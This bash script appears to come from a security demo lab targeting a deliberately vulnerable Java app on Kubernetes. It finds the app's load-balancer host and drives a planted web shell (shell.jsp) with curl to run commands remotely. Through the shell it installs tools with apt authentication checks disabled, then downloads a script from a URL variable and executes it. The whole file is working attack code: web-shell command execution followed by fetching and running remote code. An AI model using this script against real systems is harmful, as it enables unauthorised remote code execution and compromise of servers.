#!/usr/bin/env bash

export HOST=$(kubectl get svc app1-java-vuln-app-service -n app1 -o jsonpath='{.status.loadBalancer.ingress[*].hostname}')

echo
echo $HOST
echo


# Apply line endings as neccessary  # ToDo cleanup
find ./ -type f -name "*.env" -exec perl -pi -e 's/\r\n|\n|\r/\n/g' {} \;

# Read environment variables
chmod +x infra/outputs/variables.env
source ./infra/outputs/variables.env

# Helper function to remote execute commands
remote_exec () {
    echo "[+] Executing $2"
    OUT=$(curl -s --data-urlencode "cmd=$2" "http://${HOST}/shell.jsp" | tr -d '\0')
    echo
    echo
}

OUT=0
#remote_exec OUT "apt update"
#remote_exec OUT "apt install curl unzip less awscli -y"

remote_exec OUT "apt -o Acquire::Check-Valid-Until=false -o Acquire::AllowInsecureRepositories=true -o APT::Get::AllowUnauthenticated=true update"
remote_exec OUT "apt -o Acquire::Check-Valid-Until=false -o Acquire::AllowInsecureRepositories=true -o APT::Get::AllowUnauthenticated=true install curl -y"
remote_exec OUT "apt -o Acquire::Check-Valid-Until=false -o Acquire::AllowInsecureRepositories=true -o APT::Get::AllowUnauthenticated=true install unzip -y"
remote_exec OUT "apt -o Acquire::Check-Valid-Until=false -o Acquire::AllowInsecureRepositories=true -o APT::Get::AllowUnauthenticated=true install awscli -y"
remote_exec OUT "apt -o Acquire::Check-Valid-Until=false -o Acquire::AllowInsecureRepositories=true -o APT::Get::AllowUnauthenticated=true install jq -y"

remote_exec OUT "curl -o panw.sh ${SCRIPT_URL}"
remote_exec OUT "chmod +x panw.sh"
remote_exec OUT "bash panw.sh"
echo $OUT

